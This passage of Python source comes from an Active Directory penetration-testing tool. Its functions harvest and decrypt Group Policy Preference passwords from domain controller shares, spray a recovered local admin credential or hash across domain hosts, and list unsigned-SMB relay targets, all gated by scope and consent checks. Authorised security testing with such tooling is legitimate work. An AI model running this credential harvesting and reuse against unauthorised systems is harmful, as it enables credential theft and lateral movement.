    # file path ending in "Registry.xml" so the credential parser still matches.
    # Header contains "autologon" so execute_netexec_gpp's substring detector
    # ("autologon" in output) can fire when there ARE findings. The negative-case
    # line deliberately avoids "found" so the full condition
    # ("found" AND "autologon") stays False when leaks is empty.
    lines: list[str] = [
        f"SMB         {pdc:<16} 445    DC               [*] native-gpp-walker (autologon search)"
    ]
    for leak in autologin_leaks:
        lines.append(
            f"SMB         {pdc:<16} 445    DC               [+] Found credentials in {leak.unc_path}"
        )
        lines.append(
            f"SMB         {pdc:<16} 445    DC               [+] Usernames: ['{leak.username}']"
        )
        lines.append(
            f"SMB         {pdc:<16} 445    DC               [+] Domains: ['{leak.domain or ''}']"
        )
        lines.append(
            f"SMB         {pdc:<16} 445    DC               [+] Passwords: ['{leak.password}']"
        )
    if not autologin_leaks:
        # No "found" + "autologon/autologin" — avoids the false-positive detection.
        lines.append(
            f"SMB         {pdc:<16} 445    DC               [-] No Registry.xml entries with DefaultPassword"
        )
    return "\n".join(lines) + "\n"


def run_gpp_autologin(shell: Any, *, target_domain: str) -> None:
    """Harvest GPP autologon credentials natively across every DC.

    Migrated from NetExec ``-M gpp_autologin`` (which itself shells out to
    ``Get-GPPAutologon.ps1``) to the native multi-DC harvester in
    :mod:`gpp_credential_harvester`. Walks SYSVOL/NETLOGON/Replication/
    SYSVOL_DFSR/NtFrs on every DC of ``target_domain`` looking for
    Registry.xml entries that set ``DefaultPassword`` /
    ``DefaultUserName`` / ``DefaultDomainName``. The harvested output is
    then funnelled through ``execute_netexec_gpp`` via a synthesized
    NetExec-shaped stdout so the credential ingestion / report-update /
    ambiguous-domain prompts remain byte-identical with the legacy path.
    """
    import subprocess

    from adscan_internal.rich_output import mark_sensitive

    if target_domain not in shell.domains:
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(
            f"Domain '{marked_target_domain}' is not configured. Please add or select a valid domain."
        )
        return

    domain_data = shell.domains_data.get(target_domain, {}) or {}
    pdc = str(domain_data.get("pdc") or "").strip()
    auth_state = str(domain_data.get("auth") or "unauth").strip().lower()
    if not pdc:
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(
            f"PDC missing for {marked_target_domain}; cannot harvest GPP autologon."
        )
        return

    auth_type_display = {
        "auth": "Authenticated",
        "guest": "Guest Session",
        "null": "Null Session",
        "pwned": "Authenticated",
        "unauth": "Null Session",
    }.get(auth_state, "Unknown")

    log_path = _ensure_domain_smb_log_path(shell, target_domain, "gpp_autologin.log")
    targets = _resolve_dc_targets_for_gpp(shell, target_domain)

    print_operation_header(
        "GPP Autologon Extraction",
        details={
            "Domain": target_domain,
            "DCs scanned": ", ".join(targets) or pdc,
            "Auth Type": auth_type_display,
            "Module": "native_gpp_walker",
            "Output": log_path,
        },
        icon="🔑",
    )

    try:
        result = run_async_sync(_harvest_gpp_for_domain(shell, target_domain=target_domain))
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(f"Error harvesting GPP autologon on {marked_target_domain}: {exc}")
        return

    print_info_debug(
        f"[gpp-autologon] harvest done — status={result.status} "
        f"targets={result.targets_walked} shares={result.shares_walked} "
        f"autologin_leaks={len(result.autologin_leaks)} cpassword_leaks={len(result.cpassword_leaks)} "
        f"error={result.error!r}"
    )
    for leak in result.autologin_leaks:
        print_info_debug(
            f"[gpp-autologon]   user={leak.username!r} domain={leak.domain!r} "
            f"share={leak.source_share!r}"
        )

    _print_gpp_coverage_summary(
        label="gpp-autologon", result=result, requested_targets=targets
    )

    synthetic_stdout = _synthesize_netexec_autologin_stdout(pdc, result.autologin_leaks)
    if result.autologin_leaks:
        # Only dump the full synthetic stdout when there's something to ingest;
        # otherwise it's pure noise (1 header + 1 "no entries" line).
        print_info_debug(
            f"[gpp-autologon] synthesized stdout ({len(synthetic_stdout)} chars):\n{synthetic_stdout}"
        )

    try:
        workspace_cwd = shell._get_workspace_cwd()
        log_path_abs = os.path.join(
            domain_path(workspace_cwd, shell.domains_dir, target_domain, "smb"),
            "gpp_autologin.log",
        )
        os.makedirs(os.path.dirname(log_path_abs), exist_ok=True)
        with open(log_path_abs, "w", encoding="utf-8") as fh:
            fh.write(synthetic_stdout)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[gpp] failed to persist gpp_autologin.log: {exc}")

    if result.status == "error":
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(
            f"GPP autologon harvest failed on {marked_target_domain}: {result.error or '-'}"
        )
        return

    if result.status == "denied" and not result.has_findings:
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_warning(
            f"GPP autologon walker denied on {marked_target_domain} "
            f"(no readable SYSVOL/NETLOGON/FRS-staging share on any DC). Detail: {result.error or '-'}"
        )

    fake_command = (
        f"native-gpp-walker --module autologin --domain {target_domain} "
        f"--targets {','.join(targets) or pdc} --log {log_path}"
    )
    fake_proc = subprocess.CompletedProcess(
        args=[fake_command],
        returncode=0,
        stdout=synthetic_stdout,
        stderr="",
    )
    original_run_command = getattr(shell, "run_command", None)
    try:
        shell.run_command = lambda *_args, **_kwargs: fake_proc
        print_info_debug("[gpp-autologon] calling execute_netexec_gpp...")
        shell.execute_netexec_gpp(fake_command, "autologin", target_domain)
        print_info_debug("[gpp-autologon] execute_netexec_gpp returned OK")
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[gpp-autologon] execute_netexec_gpp raised: {exc}")
    finally:
        if original_run_command is not None:
            shell.run_command = original_run_command

    if result.autologin_leaks:
        print_info_verbose(
            f"[gpp] native walker harvested {len(result.autologin_leaks)} "
            f"autologon credential(s) across {len(result.targets_walked)} target(s)."
        )


def run_gpp_passwords(shell: Any, *, target_domain: str) -> None:
    """Harvest GPP cpassword leaks natively across every DC.

    Migrated from netexec ``-M gpp_password`` (which itself shelled out to
    Get-GPPPassword.py) to the unified native harvester in
    :mod:`gpp_credential_harvester`. Walks SYSVOL/NETLOGON/Replication/
    SYSVOL_DFSR/NtFrs on every DC of ``target_domain``, decrypts each
    cpassword via the Microsoft-published static AES-256 key, and never
    invokes a subprocess.

    The downstream consumer ``execute_netexec_gpp`` expects a
    ``CompletedProcess``-shaped object whose ``stdout`` matches NetExec's
    GPP module output; we synthesise that shape so the credential
    ingestion, report-field updates, and ambiguous-domain confirmation
    flow remain byte-identical with the legacy path.
    """
    import subprocess

    from adscan_internal.rich_output import mark_sensitive

    if target_domain not in shell.domains:
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(
            f"Domain '{marked_target_domain}' is not configured. Please add or select a valid domain."
        )
        return

    domain_data = shell.domains_data.get(target_domain, {}) or {}
    pdc = str(domain_data.get("pdc") or "").strip()
    auth_state = str(domain_data.get("auth") or "unauth").strip().lower()
    if not pdc:
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(
            f"PDC missing for {marked_target_domain}; cannot harvest GPP passwords."
        )
        return

    auth_type_display = {
        "auth": "Authenticated",
        "guest": "Guest Session",
        "null": "Null Session",
        "pwned": "Authenticated",
        "unauth": "Null Session",
    }.get(auth_state, "Unknown")

    log_path = _ensure_domain_smb_log_path(shell, target_domain, "gpp_password.log")
    targets = _resolve_dc_targets_for_gpp(shell, target_domain)

    print_operation_header(
        "GPP Password Extraction",
        details={
            "Domain": target_domain,
            "DCs scanned": ", ".join(targets) or pdc,
            "Auth Type": auth_type_display,
            "Module": "native_gpp_walker",
            "Output": log_path,
        },
        icon="🔑",
    )

    try:
        result = run_async_sync(_harvest_gpp_for_domain(shell, target_domain=target_domain))
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(f"Error harvesting GPP passwords on {marked_target_domain}: {exc}")
        return

    print_info_debug(
        f"[gpp-password] harvest done — status={result.status} "
        f"targets={result.targets_walked} shares={result.shares_walked} "
        f"cpassword_leaks={len(result.cpassword_leaks)} error={result.error!r}"
    )
    for leak in result.cpassword_leaks:
        print_info_debug(
            f"[gpp-password]   user={leak.username!r} cleartext={'YES' if leak.cleartext else 'NO'} "
            f"xml_type={leak.xml_type!r} share={leak.source_share!r}"
        )

    _print_gpp_coverage_summary(
        label="gpp-password", result=result, requested_targets=targets
    )

    leaks = result.cpassword_leaks
    status = result.status
    error = result.error

    output_lines: list[str] = []
    output_lines.append(
        f"SMB         {pdc:<16} 445    DC               [*] gpp_password - native walker"
    )
    decrypted_count = 0
    for leak in leaks:
        username = leak.username or "<unknown>"
        password = leak.cleartext or ""
        unc_path = leak.unc_path or ""
        if password:
            decrypted_count += 1
            output_lines.append(
                f"SMB         {pdc:<16} 445    DC               [+] Found cpassword in {unc_path}"
            )
            output_lines.append(
                f"SMB         {pdc:<16} 445    DC               [+] userName: {username}"
            )
            output_lines.append(
                f"SMB         {pdc:<16} 445    DC               [+] Password: {password}"
            )
    if not leaks:
        output_lines.append(
            f"SMB         {pdc:<16} 445    DC               [-] No Group Policy credentials detected"
        )

    synthetic_stdout = "\n".join(output_lines) + "\n"

    try:
        workspace_cwd = shell._get_workspace_cwd()
        log_path_abs = os.path.join(
            domain_path(workspace_cwd, shell.domains_dir, target_domain, "smb"),
            "gpp_password.log",
        )
        os.makedirs(os.path.dirname(log_path_abs), exist_ok=True)
        with open(log_path_abs, "w", encoding="utf-8") as fh:
            fh.write(synthetic_stdout)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[gpp] failed to persist gpp_password.log: {exc}")

    if status == "error":
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_error(
            f"GPP password harvest failed on {marked_target_domain}: {error or '-'}"
        )
        return

    if status == "denied":
        marked_target_domain = mark_sensitive(target_domain, "domain")
        print_warning(
            f"GPP walker denied on {marked_target_domain} (no readable SYSVOL/Replication "
            f"share). Detail: {error or '-'}"
        )

    fake_command = (
        f"native-gpp-walker --target {pdc} --domain {target_domain} --log {log_path}"
    )
    fake_proc = subprocess.CompletedProcess(
        args=[fake_command],
        returncode=0,
        stdout=synthetic_stdout,
        stderr="",
    )
    original_run_command = getattr(shell, "run_command", None)
    try:
        shell.run_command = lambda *_args, **_kwargs: fake_proc
        shell.execute_netexec_gpp(fake_command, "passwords", target_domain)
    finally:
        if original_run_command is not None:
            shell.run_command = original_run_command

    if leaks:
        print_info_verbose(
            f"[gpp] native walker harvested {len(leaks)} cpassword entry(ies); "
            f"{decrypted_count} decrypted."
        )


def local_credential_reuse_consented(shell: Any, *, prompt: str) -> bool:
    """Decide whether to try a recovered local credential on the other hosts.

    The single consent seam of the ``module:local_credential_reuse`` scan-policy
    check, shared by every surface that offers it (a stored local credential,
    the post-SAM-dump offer). When the active policy switches the check off,
    nothing is asked and the refusal is explained once. Otherwise the prompt
    defaults to yes only when a scan policy is in force (and therefore enables
    the check): an unattended run resolves to the default, so it tries the
    credential on other hosts only under a policy that turns the check on.

    Args:
        shell: The pentest shell.
        prompt: The yes/no question shown to an interactive operator.

    Returns:
        True when the reuse check should run.
    """
    from adscan_core.rich_output import confirm_ask  # noqa: PLC0415
    from adscan_internal.services.scan_phases import (  # noqa: PLC0415
        LOCAL_CREDENTIAL_REUSE_CHECK_ID,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
        policy_active,
    )

    if not gate_check_runner(shell, LOCAL_CREDENTIAL_REUSE_CHECK_ID):
        return False
    enabled_by_policy = policy_active(shell)
    if not enabled_by_policy:
        print_info_debug(
            "[local_reuse] no scan policy in force: the reuse check defaults to "
            "skip and runs only on an explicit yes."
        )
    return bool(_prompt_events.ask_as("smb.local_credential_reuse_consented", confirm_ask)(prompt, default=enabled_by_policy))


def run_local_cred_reuse(
    shell: Any,
    *,
    domain: str,
    username: str,
    credential: str,
    prompt_dump_after_reuse: bool = False,
) -> dict[str, Any] | None:
    """Test local admin credential reuse across enabled computers.

    The execution seam of the ``module:local_credential_reuse`` scan-policy
    check: when the active policy switches it off, nothing is sent and the
    refusal is explained once through the scan-policy notice SSOT.
    """
    from adscan_internal import print_operation_header
    from adscan_internal.services.scan_phases import (  # noqa: PLC0415
        LOCAL_CREDENTIAL_REUSE_CHECK_ID,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
    )

    if not gate_check_runner(shell, LOCAL_CREDENTIAL_REUSE_CHECK_ID):
        return None

    cred_type = "Hash" if shell.is_hash(credential) else "Password"
    print_operation_header(
        "Local Administrator Credential Reuse Test",
        details={
            "Domain": domain,
            "Username": username,
            "Credential Type": cred_type,
            "Target": "All Enabled Computers",
            "Authentication": "Local",
            "Threads": "16",
        },
        icon="🔄",
    )

    import subprocess

    workspace_dir = getattr(shell, "current_workspace_dir", None) or os.getcwd()
    scope_preference = resolve_domain_service_scope_preference(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
        prompt_title="Choose the target scope for SMB multi-host checks:",
    )
    targets_file, source = resolve_domain_service_target_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
        scope_preference=scope_preference,
    )
    if not targets_file:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(f"No host targets are available for domain {marked_domain}.")
        return None
    print_info(
        "Checking for local admin creds reuse (Please be patient, this might take a while on large domains)"
    )
    targeting_notice = consume_service_targeting_fallback_notice(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        source=source,
    )
    if targeting_notice:
        print_info(targeting_notice)
    print_info_debug(
        f"[smb] using domain target file source={source} "
        f"for {mark_sensitive(domain, 'domain')}: {mark_sensitive(targets_file, 'path')}"
    )
    print_info(
        f"SMB local-reuse scope: {mark_sensitive(source, 'detail')} "
        f"({count_target_file_entries(targets_file)} target(s))"
    )

    # Never a domain controller: it has no local accounts, so a "local" sign-in
    # there is checked against the DOMAIN account of the same name.
    from adscan_internal.services.local_reuse_targets import (  # noqa: PLC0415
        announce_skipped_domain_controllers,
        domain_controller_matcher,
        split_out_domain_controllers,
    )

    is_dc = domain_controller_matcher(shell, domain)
    all_hosts, skipped_dcs = split_out_domain_controllers(
        load_target_entries(targets_file), is_dc
    )
    announce_skipped_domain_controllers(skipped_dcs, domain=domain)
    # Engagement scope before the 445 gate and the sweep: an excluded host gets
    # no probe and no sign-in, and no "not reused" result is recorded for it.
    coverage = SweepCoverage()
    all_hosts = _smb_hosts_in_scope(
        shell,
        all_hosts,
        domain=domain,
        surface="local_cred_reuse_check",
        what="Local credential reuse check",
        coverage=coverage,
    )
    if not all_hosts:
        print_warning(
            f"No member hosts to test for local credential reuse in {mark_sensitive(domain, 'domain')}."
        )
        return None

    # Liveness re-gate on 445 — skip hosts down since the port scan so a stale
    # dead host does not stall a worker (mirrors run_auth_shares / the native SMB
    # privilege sweep).
    ordered_hosts = all_hosts
    if len(all_hosts) > 1:
        from adscan_internal.services.host_reachability_filter import (  # noqa: PLC0415
            filter_reachable_hosts_sync,
            print_reachability_summary,
            scope_excluded_hosts,
        )

        reach = filter_reachable_hosts_sync(
            all_hosts, port=445, scope_surface="local_cred_reuse_check"
        )
        note_outside_scope(coverage, scope_excluded_hosts(reach))
        print_reachability_summary(reach, service_label="SMB")
        ordered_hosts = list(reach.reachable)

    # Mass-auth safety (sweep_credential SSOT): a local Administrator / local user
    # is NOT a domain principal — it has no Kerberos TGT to pre-mint, so this
    # sweep intentionally does NOT route through ``resolve_sweep_credential`` (same
    # carve-out the MSSQL SQL-auth branch takes). It is inherently domain-lockout
    # safe because every per-host config sets the credential domain to the TARGET
    # host itself (local-SAM validation), never the AD domain — so a wrong local
    # credential can only ever touch a per-machine local SAM, never a domain
    # account's badPwdCount.
    is_hash = bool(shell.is_hash(credential))
    from adscan_internal.services.async_bridge import run_async_sync  # noqa: PLC0415

    with sweep_step("local_cred_reuse_check", label="Local credential reuse check") as step:
        results = run_async_sync(
            _sweep_local_cred_reuse(
                ordered_hosts,
                domain=domain,
                username=username,
                credential=credential,
                is_hash=is_hash,
                is_domain_controller=is_dc,
                should_stop=step.should_stop,
                coverage=coverage,
                shell=shell,
            )
        )
        finish_sweep_step(step, coverage)
        announce_not_checked(label="Local credential reuse check", coverage=coverage)
        if stop_ends_operation(step):
            # A skipped phase or a stopped scan: record what was checked, but do
            # not open the follow-up dump prompts.
            prompt_dump_after_reuse = False
        synthetic_output = _synthesize_local_cred_reuse_output(results)

        # Persist the NetExec-shaped log the downstream renderer reads (the same
        # relative path the retired ``--log`` wrote). ``execute_local_cred_reuse``
        # parses THIS file — the synthetic CompletedProcess below carries empty
        # stdout so outcomes are counted exactly once (from the log, not twice).
        log_rel = f"domains/{domain}/smb/{username}_cred_reuse.txt"
        try:
            os.makedirs(os.path.dirname(log_rel), exist_ok=True)
            with open(log_rel, "w", encoding="utf-8") as handle:
                handle.write(synthetic_output)
        except OSError as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                f"[local_reuse] failed to persist {log_rel}: {exc}"
            )

        # Feed the untouched persistence + attack-graph + panel renderer
        # (``PentestShell.execute_local_cred_reuse``) via a synthetic CompletedProcess,
        # exactly like the native GPP walker feeds ``execute_netexec_gpp``. This keeps
        # the LocalAdminPassReuse edge creation and the reuse panels intact while the
        # data comes from the native aiosmb sweep instead of a netexec subprocess.
        fake_command = (
            f"native-smb-local-auth-sweep --domain {domain} --user {username}"
        )
        fake_proc = subprocess.CompletedProcess(
            args=[fake_command],
            returncode=0,
            stdout="",
            stderr="",
        )
        original_run_command = getattr(shell, "run_command", None)
        try:
            shell.run_command = lambda *_args, **_kwargs: fake_proc
            try:
                return shell.execute_local_cred_reuse(
                    fake_command,
                    domain,
                    username,
                    credential,
                    prompt_dump_after_reuse=prompt_dump_after_reuse,
                )
            except TypeError:
                # Backward compatibility for shells that still expose the legacy signature.
                return shell.execute_local_cred_reuse(
                    fake_command, domain, username, credential
                )
        finally:
            if original_run_command is not None:
                shell.run_command = original_run_command


async def _sweep_local_cred_reuse(
    hosts: list[str],
    *,
    domain: str,
    username: str,
    credential: str,
    is_hash: bool,
    timeout: int = 15,
    max_workers: int | None = None,
    is_domain_controller: Any = None,
    should_stop: Any = None,
    coverage: Any = None,
    shell: Any = None,
) -> list[Any]:
    """Probe local-account credential reuse across hosts via native aiosmb.

    ``shell`` is the session whose engagement scope applies: the shared batch
    partitions the hosts before its fan-out, so an excluded host is never
    contacted even when a caller did not narrow the list first.

    Honours the scan control plane (``should_stop``, default the running
    step's): after a stop only the checked hosts come back and ``coverage``
    names the rest, so none of them is read as "not reused".

    ``is_domain_controller`` (``local_reuse_targets.domain_controller_matcher``)
    drops any domain controller still in ``hosts`` and is handed to the config
    builder, which refuses a DC target outright.

    Each per-host config authenticates in LOCAL-auth mode through
    ``smb_privilege.local_account_privilege_config``: the NTLM domain is the
    host's own account domain, so the DC is never consulted and a wrong
    credential can only ever touch a per-machine local SAM (domain-lockout
    safe); Kerberos is never requested; and the lockout guard
    (``adscan_core.auth_attempt_guard``) keys each attempt to the host's own
    realm, counting failures per local account per host.

    Returns one ``SMBPrivilegeResult`` per host (ADMIN == netexec ``Pwn3d!``).
    Never raises — the underlying batch maps failures to result statuses.
    """
    from adscan_internal.services.smb_access_probe_service import (  # noqa: PLC0415
        get_smb_probe_worker_count,
    )
    from adscan_internal.services.smb_privilege import (  # noqa: PLC0415
        check_smb_privilege_batch,
        local_account_privilege_config,
    )

    if is_domain_controller is not None:
        hosts = [host for host in hosts if not is_domain_controller(host)]
    if not hosts:
        return []

    # Local-auth through the one local-account config SSOT: the host's own
    # account domain (never the AD domain), never Kerberos, guard-keyed per host.
    configs = [
        local_account_privilege_config(
            host=host,
            username=username,
            credential=credential,
            is_hash=is_hash,
            timeout=timeout,
            is_domain_controller=is_domain_controller,
        )
        for host in hosts
    ]
    workers = max(1, min(max_workers or get_smb_probe_worker_count(), len(configs)))
    return await check_smb_privilege_batch(
        configs,
        max_concurrency=workers,
        should_stop=should_stop,
        coverage=coverage,
        shell=shell,
    )


def _synthesize_local_cred_reuse_output(results: Any) -> str:
    """Render native local-auth results as NetExec-style SMB log lines.

    ``PentestShell.execute_local_cred_reuse`` parses NetExec ``smb`` output via
    :func:`parse_local_cred_reuse_targets` / :func:`parse_local_cred_reuse_outcomes`.
    Emitting the same textual shape lets the native sweep reuse that untouched
    persistence / attack-graph / panel logic. Only the target columns and the
    ``(Pwn3d!)`` / ``STATUS_*`` markers the parsers key on are reproduced — the
    captured credential is never written into the synthesized line.
    """
    from adscan_internal.services.smb_privilege import (  # noqa: PLC0415
        SMBPrivilegeStatus,
    )

    lines: list[str] = []
    for result in results or []:
        ip = str(getattr(result, "target_ip", "") or "").strip()
        host = str(getattr(result, "target_hostname", "") or "").strip() or ip
        user = str(getattr(result, "username", "") or "").strip()
        if not ip and not host:
            continue
        account = f"{host}\\{user}" if host else user
        status = getattr(result, "status", None)
        if status == SMBPrivilegeStatus.ADMIN:
            lines.append(f"SMB  {ip}  445  {host}  [+] {account} (Pwn3d!)")
        elif status == SMBPrivilegeStatus.NOT_ADMIN:
            lines.append(f"SMB  {ip}  445  {host}  [+] {account}")
        elif status == SMBPrivilegeStatus.AUTH_FAILED:
            code_match = _LOCAL_REUSE_FAILURE_CODE_RE.search(
                str(getattr(result, "error", "") or "")
            )
            code = code_match.group("code") if code_match else "STATUS_LOGON_FAILURE"
            lines.append(f"SMB  {ip}  445  {host}  [-] {account} {code}")
        else:  # UNREACHABLE / ERROR
            lines.append(f"SMB  {ip}  445  {host}  [-] {account} Connection Error")
    return ("\n".join(lines) + "\n") if lines else ""


_LOCAL_REUSE_IPV4_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
_LOCAL_REUSE_SMB_LINE_RE = re.compile(
    r"^\s*SMB\s+(?P<target>\S+)\s+\d+\s+(?P<host>[A-Za-z0-9_.-]+)\s+\[(?P<status>[^\]]+)\]\s+(?P<rest>.*)$"
)
_LOCAL_REUSE_FAILURE_CODE_RE = re.compile(
    r"\b(?P<code>(?:STATUS|NT_STATUS|KDC_ERR)_[A-Z0-9_]+)\b"
)


def parse_local_cred_reuse_targets(log_text: str) -> list[dict[str, str]]:
    """Parse NetExec local-auth output and return successful local-admin targets."""
    if not log_text:
        return []

    seen: set[tuple[str, str, str]] = set()
    targets: list[dict[str, str]] = []

    for raw_line in log_text.splitlines():
        line = strip_ansi_codes(raw_line)
        parsed = _LOCAL_REUSE_SMB_LINE_RE.match(line)
        if not parsed and "SMB " in line:
            smb_idx = line.find("SMB ")
            if smb_idx > 0:
                parsed = _LOCAL_REUSE_SMB_LINE_RE.match(line[smb_idx:])
        if not parsed:
            continue
        rest = str(parsed.group("rest") or "")
        # Keep only confirmed local admin sessions.
        if "(pwn3d" not in rest.lower():
            continue

        target = str(parsed.group("target") or "").strip()
        hostname = str(parsed.group("host") or "").strip()
        ip_match = _LOCAL_REUSE_IPV4_RE.search(target)
        ip = ip_match.group(0) if ip_match else ""
        if not ip:
            ip_match = _LOCAL_REUSE_IPV4_RE.search(rest)
            ip = ip_match.group(0) if ip_match else ""

        dedupe_key = (target.lower(), hostname.lower(), ip.lower())
        if dedupe_key in seen:
            continue
        seen.add(dedupe_key)
        targets.append(
            {
                "target": target,
                "hostname": hostname,
                "ip": ip,
            }
        )

    return targets


def parse_local_cred_reuse_outcomes(log_text: str) -> dict[str, int]:
    """Parse NetExec local-auth output and summarize non-Pwn3d outcomes.

    The result helps explain why potential reuse candidates were filtered out
    during active validation (for example `STATUS_ACCOUNT_DISABLED`,
    `STATUS_LOGON_FAILURE`, `KDC_ERR_C_PRINCIPAL_UNKNOWN`).
    """
    if not log_text:
        return {}

    counts: Counter[str] = Counter()
    for raw_line in log_text.splitlines():
        line = strip_ansi_codes(raw_line)
        parsed = _LOCAL_REUSE_SMB_LINE_RE.match(line)
        if not parsed and "SMB " in line:
            smb_idx = line.find("SMB ")
            if smb_idx > 0:
                parsed = _LOCAL_REUSE_SMB_LINE_RE.match(line[smb_idx:])
        if not parsed:
            continue

        rest = str(parsed.group("rest") or "").strip()
        if not rest:
            continue
        if "(pwn3d" in rest.lower():
            counts["PWN3D"] += 1
            continue

        failure = _LOCAL_REUSE_FAILURE_CODE_RE.search(rest)
        if failure:
            counts[str(failure.group("code")).upper()] += 1
            continue
        if "Connection Error" in rest:
            counts["CONNECTION_ERROR"] += 1
            continue
        counts["OTHER_FAILURE"] += 1

    return dict(counts)


def _collect_unsigned_relay_from_graph(shell: Any, *, domain: str) -> list[str] | None:
    """Return hosts with SMB signing NOT required from the collector graph.

    The native SMB collector's negotiate persists ``smb_signing_required`` per
    Computer node; a relay target is a host where that is ``False``. Prefer this
    already-collected posture over a fresh probe. Returns ``None`` when no host
    inventory carries signing posture yet (graph missing / no Computer node has
    an ``smb_signing_required`` property), so the caller falls back to a live sweep.
    """
    from adscan_internal.services.attack_graph_service import load_attack_graph

    graph = load_attack_graph(shell, domain)
    nodes = graph.get("nodes") if isinstance(graph, dict) else None
    if not isinstance(nodes, dict):
        return None

    unsigned: list[str] = []
    probed_any = False
    for node in nodes.values():
        if not isinstance(node, dict):
            continue
        if str(node.get("kind") or "").strip().lower() != "computer":
            continue
        props = node.get("properties")
        props = props if isinstance(props, dict) else {}
        signing_required = props.get("smb_signing_required")
        if signing_required is None:
            continue  # this host was not SMB-probed by the collector
        probed_any = True
        if signing_required is False:
            host = str(node.get("name") or props.get("samaccountname") or "").strip()
            if host:
                unsigned.append(host)

    if not probed_any:
        return None
    return unsigned


async def _probe_unsigned_relay_hosts(
    hosts: list[str],
    *,
    timeout: float | None = None,
    concurrency: int | None = None,
    admit: Any = None,
) -> list[str]:
    """Return the hosts whose SMB signing is NOT required (relay-able).

    ``admit`` is the engagement scope's per-host check (``host_contact_gate``),
    asked right before each host's negotiate: a host it keeps out is not
    contacted and is never listed as a relay target.

    Native bounded-concurrency sweep using ``smb_collector.negotiate_only`` (the
    unauthenticated negotiate that reports ``smb_signing_required``) — the same
    signal NetExec ``--gen-relay-list`` keyed on, with no subprocess. A host that
    errors or does not report signing posture is treated as NOT relay-able
    (conservative: never emit a target we could not confirm is unsigned).
    """
    import asyncio

    from adscan_core.scan_pacing import active_pacing, component_pacing
    from adscan_core.scan_pacing.pacing_runtime import active_runtime
    from adscan_internal.services.collector.smb_collector import negotiate_only

    # Unset values come from the scan pacing (``probe.smb_negotiate``: 64 / 10 s).
    pacing = component_pacing(active_pacing(), "probe.smb_negotiate")
    timeout = pacing["timeout_s"] if timeout is None else timeout
    runtime = active_runtime()
    sem = runtime.semaphore(pacing["concurrency"] if concurrency is None else concurrency)

    async def _one(host: str) -> str | None:
        async with sem:
            if admit is not None and not await asyncio.to_thread(admit, host):
                return None
            await runtime.before_op(host)
            try:
                props = await negotiate_only(host, 445, int(timeout))
            except Exception:  # noqa: BLE001 — unreachable/errored host is not a target
                return None
            if props and props.get("smb_signing_required") is False:
                return host
            return None

    results = await asyncio.gather(*[_one(h) for h in hosts])
    return [h for h in results if h]


def run_smb_relay_targets(shell: Any, *, domain: str) -> None:
    """Enumerate SMB relay targets (hosts with unsigned SMB) via native negotiate."""
    from adscan_internal.rich_output import mark_sensitive

    marked_domain = mark_sensitive(domain, "domain")
    workspace_dir = getattr(shell, "current_workspace_dir", None) or os.getcwd()
    scope_preference = resolve_domain_service_scope_preference(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
        prompt_title="Choose the target scope for SMB multi-host checks:",
    )
    targets_file, source = resolve_domain_service_target_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
        scope_preference=scope_preference,
    )
    if not targets_file:
        print_error(f"No host targets are available for domain {marked_domain}.")
        return
    targeting_notice = consume_service_targeting_fallback_notice(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        source=source,
    )
    if targeting_notice:
        print_info(targeting_notice)
    print_info_debug(
        f"[smb] using domain target file source={source} "
        f"for {marked_domain}: {mark_sensitive(targets_file, 'path')}"
    )
    print_info(
        f"SMB relay scope: {mark_sensitive(source, 'detail')} "
        f"({count_target_file_entries(targets_file)} target(s))"
    )

    username = shell.domains_data.get(shell.domain, {}).get("username", "N/A")
    print_operation_header(
        "SMB Relay Target Enumeration",
        details={
            "Domain": domain,
            "Username": username,
            "Protocol": "SMB",
            "Target": "Hosts with unsigned SMB",
            "Method": "Native SMB negotiate (signing posture)",
            "Output": f"domains/{domain}/smb/relay_targets.txt",
        },
        icon="🎯",
    )

    # Prefer the SMB signing posture the native collector already gathered
    # (smb_signing_required per Computer node); only fall back to a live negotiate
    # sweep over the resolved targets when no host inventory carries it yet.
    unsigned = _collect_unsigned_relay_from_graph(shell, domain=domain)
    if unsigned is None:
        from adscan_internal.services.async_bridge import run_async_sync

        hosts = _smb_hosts_in_scope(
            shell,
            load_target_entries(targets_file),
            domain=domain,
            surface="smb_signing_probe",
            what="SMB signing check",
        )
        signing_gate = host_contact_gate(
            shell,
            hosts,
            surface="smb_signing_probe",
            what="SMB signing check",
            domain=str(domain or "").strip() or None,
        )
        unsigned = run_async_sync(_probe_unsigned_relay_hosts(hosts, admit=signing_gate.admits))
    relay_file = os.path.join(shell.domains_dir, domain, "smb", "relay_targets.txt")
    os.makedirs(os.path.dirname(relay_file), exist_ok=True)
    with open(relay_file, "w", encoding="utf-8") as handle:
